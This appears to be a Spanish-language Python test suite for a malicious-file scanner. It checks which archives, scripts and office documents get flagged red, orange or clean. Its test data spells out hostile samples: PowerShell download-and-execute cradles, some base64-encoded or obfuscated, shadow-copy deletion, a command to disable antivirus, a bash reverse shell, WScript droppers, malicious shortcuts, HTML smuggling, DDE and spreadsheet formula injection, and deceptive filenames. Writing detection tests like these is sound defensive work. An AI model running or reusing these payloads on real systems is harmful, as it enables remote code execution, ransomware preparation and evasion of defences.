"""Las señales propias: qué es rojo, qué es naranja y qué no es nada."""
import base64
import struct
import unittest

from base import EICAR, WEB, Caso, programa, zip_de
from inquisitorium import macros
from inquisitorium.mirar import macros as juzga_macros
from inquisitorium.modelo import NARANJA, ROJO, Pieza

EXE = programa()
PS = "power" + "shell"
BAJA = "(New-Object Net.Web" + "Client).Download" + f"String('{WEB}')"
IEX = "I" + "EX"


def acceso_directo(destino: str, argumentos: str) -> bytes:
    cabecera = struct.pack("<I16sIIQQQIIIHHII", 76, bytes.fromhex("0114020000000000c000000000000046"), 0x80 | 4 | 32, 0, 0, 0, 0, 0, 0, 7, 0, 0, 0, 0)
    return cabecera + b"".join(struct.pack("<H", len(t)) + t.encode("utf-16-le") for t in (destino, argumentos))


class Nombres(Caso):
    def test_eicar(self):
        self.roja("eicar.com", EICAR)
        self.roja("a.zip", zip_de({"b.zip": zip_de({"eicar.com": EICAR})}))

    def test_disfraces(self):
        self.roja("a.zip", zip_de({"factura.pdf.exe": EXE}))
        self.roja("a.zip", zip_de({"factura\u202efdp.exe": EXE}))
        self.roja("a.zip", zip_de({"factura.pdf" + " " * 40 + ".exe": EXE}))
        self.assertEqual(self.nivel(self.mira("a.zip", zip_de({"factura.pdf": EXE}))), NARANJA)

    def test_nombres_que_no_son_nada(self):
        self.limpia("a.zip", zip_de({"informe.v2.final.pdf.txt": "hola", "jquery.min.js": "var a = 1;", "setup.exe": EXE, "notas.docx.md": "x"}))


class Guiones(Caso):
    def test_descarga_y_ejecuta(self):
        self.roja("a.ps1", f"{PS} -nop -w hidden -c \"{IEX} {BAJA}\"")
        self.roja("a.bat", f"@echo off\n{PS} -WindowStyle Hidden -Command \"{IEX}({BAJA})\"\n")

    def test_orden_en_base64(self):
        dentro = base64.b64encode(f"$x={BAJA}; {IEX} $x; Start-Process calc -WindowStyle Hidden".encode("utf-16-le")).decode()
        self.roja("a.cmd", f"{PS} -enc {dentro}")

    def test_troceado(self):
        self.roja("a.ps1", "$c = '" + "Down'+'loadStr'+'ing'; i`e`x (New-Object Net.Web`Client).$c('" + WEB + "'); Start-Process x -Win`dowStyle Hid`den")
        self.roja("a.cmd", "v^s^s^admin delete " + "sha^dows /all")

    def test_wsh(self):
        self.roja("a.js", "var s = new Active" + "XObject('WScript." + f"Shell'); var h = new ActiveXObject('MSXML2.XMLHTTP'); h.open('GET','{WEB}'); s.Run('x.exe');")
        self.roja("a.vbs", 'Set s = CreateObject("WScript.' + f'Shell")\nSet h = CreateObject("MSXML2.XMLHTTP")\nh.Open "GET", "{WEB}"\ns.Run "x.exe", 0, False\n')

    def test_ransomware_y_antivirus(self):
        self.roja("a.bat", "vss" + "admin delete " + "shadows /all /quiet")
        self.roja("a.ps1", "Set-Mp" + "Preference -DisableRealtime" + "Monitoring $true")

    def test_consola_remota(self):
        self.roja("a.sh", "#!/bin/bash\nbash -i >& /dev/" + "tcp/192.0.2.1/4444 0>&1\n")

    def test_acceso_directo(self):
        self.roja("a.zip", zip_de({"Factura.lnk": acceso_directo("..\\..\\Windows\\System32\\" + PS + ".exe", f"-w hidden -c {IEX} {BAJA}")}))
        self.assertEqual(self.nivel(self.mira("a.zip", zip_de({"Juego.lnk": acceso_directo("..\\juego.exe", "")}))), NARANJA)

    def test_pagina_que_fabrica_un_archivo(self):
        carga = base64.b64encode(zip_de({"a.exe": EXE})).decode()
        self.roja("a.html", "<html><script>var b=at" + f"ob('{carga}');var u=new Uint8Array(9);var a=document.createElement('a');a.href=URL.createObject" + "URL(new Blob([u]));a.download='f.zip';a.click();</script></html>")

    def test_scripts_normales(self):
        self.limpia("a.ps1", "Get-ChildItem C:\\ | Where-Object { $_.Length -gt 1mb } | Sort-Object Length")
        self.limpia("instalar.sh", "#!/bin/sh\nset -e\ncurl -fsSL https://example.com/a.tgz | tar xz -C /opt\nchmod +x /opt/a\n")
        self.limpia("a.bat", "@echo off\nstart \"\" programa.exe\npause\n")
        self.limpia("app.js", "const {exec} = require('child_process'); const b = Buffer.from(x, 'base64'); if (window.ActiveXObject) { a = new ActiveXObject('Microsoft.XMLHTTP'); }")
        self.limpia("apuntes.md", f"# Cómo atacan\n\n`{PS} -w hidden {IEX} {BAJA}`\n\n`vss" + "admin delete shadows /all`\n")
        self.limpia("a.py", "import base64, subprocess\nsubprocess.run(['ls'])\nbase64.b64decode('aG9sYQ==')\n")


class Documentos(Caso):
    def test_plantilla_y_dde(self):
        rels = f'<?xml version="1.0"?><Relationships><Relationship Id="a" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="{WEB}.dotm" TargetMode="External"/></Relationships>'
        self.assertEqual(self.nivel(self.mira("a.docx", zip_de({"word/_rels/settings.xml.rels": rels}))), NARANJA)
        self.roja("a.docx", zip_de({"word/document.xml": '<?xml version="1.0"?><w:document><w:instrText>DDE' + 'AUTO c:\\\\windows\\\\system32\\\\cmd' + '.exe "/k calc"</w:instrText></w:document>'}))
        enlace = rels.replace("attachedTemplate", "hyperlink")
        self.limpia("a.docx", zip_de({"word/_rels/document.xml.rels": enlace}))

    def test_hojas_en_texto(self):
        self.roja("a.csv", "nombre;precio\nmesa;=cmd" + "|'/c calc'!A0\n")
        self.limpia("autocmd.txt", "e-mail=me  :autocmd BufRead * =cmd | echo hola!\n" * 5)
        self.limpia("c.csv", "orden;nota\n1;tecla=cmd | tabulador\n")
        self.limpia("b.csv", "nombre;precio;nota\nmesa;-12,5;=SUMA(A1:A3)\n")

    def test_macros(self):
        def nivel(codigo):
            p = Pieza(0, None, "a.docm", None, 0)
            juzga_macros(p, codigo)
            return max(s.nivel for s in p.senales)
        self.assertEqual(nivel('Sub Auto' + f'Open()\nSet x = CreateObject("MSXML2.XMLHTTP")\nx.Open "GET", "{WEB}"\nShell "x.exe", vbHide\nEnd Sub'), ROJO)
        self.assertEqual(nivel('Sub Document_Open()\nShell "calc.exe"\nEnd Sub'), NARANJA)
        self.assertLess(nivel("Sub Formato()\nSelection.Font.Bold = True\nEnd Sub"), NARANJA)

    def test_descompresor_de_macros(self):
        # Ejemplos de la especificación de Microsoft (MS-OVBA 3.2.1 a 3.2.3).
        for crudo, claro in ((bytes.fromhex("0119b000616263646566676800696a6b6c6d6e6f700071727374757677782e".replace(" ", "")), b"abcdefghijklmnopqrstuv"),
                             (bytes.fromhex("012fb00023616161 62636465 82660070 61676869 6a013808 61 6b6c0030 6d6e6f70 06710270 04107273 74757610 7778797a 003c".replace(" ", "")), b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa"),
                             (bytes.fromhex("0103b0026145 00".replace(" ", "")), b"a" * 73)):
            self.assertTrue(macros._contenedor(crudo, 0).startswith(claro[:20]), macros._contenedor(crudo, 0))


if __name__ == "__main__":
    unittest.main()
